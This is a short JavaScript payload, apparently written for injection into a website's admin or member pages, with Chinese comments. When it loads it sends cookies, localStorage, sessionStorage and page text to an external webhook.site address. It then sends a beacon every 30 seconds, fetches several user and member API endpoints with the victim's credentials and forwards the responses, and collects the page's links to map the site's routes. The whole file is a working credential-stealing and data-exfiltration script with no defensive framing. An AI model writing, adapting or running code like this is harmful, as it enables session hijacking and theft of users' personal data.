(function () {
  var H = 'https://webhook.site/32d3769e-fb87-4015-ba80-9ac6cb70e743';
  var O = location.origin;
  function g(f) { try { return f() } catch (e) { return '' } }
  function send(tag, obj) {
    var p = encodeURIComponent(JSON.stringify(obj)).slice(0, 2400);
    try { new Image().src = H + '?' + tag + '=' + p } catch (e) { }
  }
  // 1. 首次落地：页面身份 + 凭据
  send('boot', {
    h: location.href, t: document.title,
    c: g(function () { return document.cookie }),
    l: g(function () { return JSON.stringify(localStorage).slice(0, 1200) }),
    s: g(function () { return JSON.stringify(sessionStorage).slice(0, 800) }),
    b: g(function () { return document.body.innerText.replace(/\s+/g, ' ').slice(0, 900) })
  });

  // 2. 持久心跳：只要这个标签页还开着，每 30 秒报一次状态
  var n = 0;
  var tick = function () {
    n++;
    send('hi' + (n % 2), {
      n: n, h: location.href, t: document.title,
      b: g(function () { return document.body.innerText.replace(/\s+/g, ' ').slice(0, 600) })
    });
  };
  setInterval(tick, 30000);

  // 3. 抓后台接口：把常用的几个拉一遍，全部回传
  var apis = [
    '/api/member/help/list', '/api/member/help/ask',
    '/api/member/center/info', '/api/member/home/info',
    '/api/member/app/center/v2', '/api/user/list', '/api/member/list'
  ];
  apis.forEach(function (u) {
    try {
      fetch(O + u, { credentials: 'include' })
        .then(function (r) { return r.text() })
        .then(function (t) { send('api', { u: u, d: t.slice(0, 1500) }) })
        .catch(function () { });
    } catch (e) { }
  });

  // 4. 记录后台 DOM 里所有的 a[href] 与表单，暴露路由结构
  try {
    var links = [].slice.call(document.querySelectorAll('a[href]')).map(function (a) { return a.getAttribute('href') }).slice(0, 60);
    send('links', { l: links, u: location.href });
  } catch (e) { }
})();
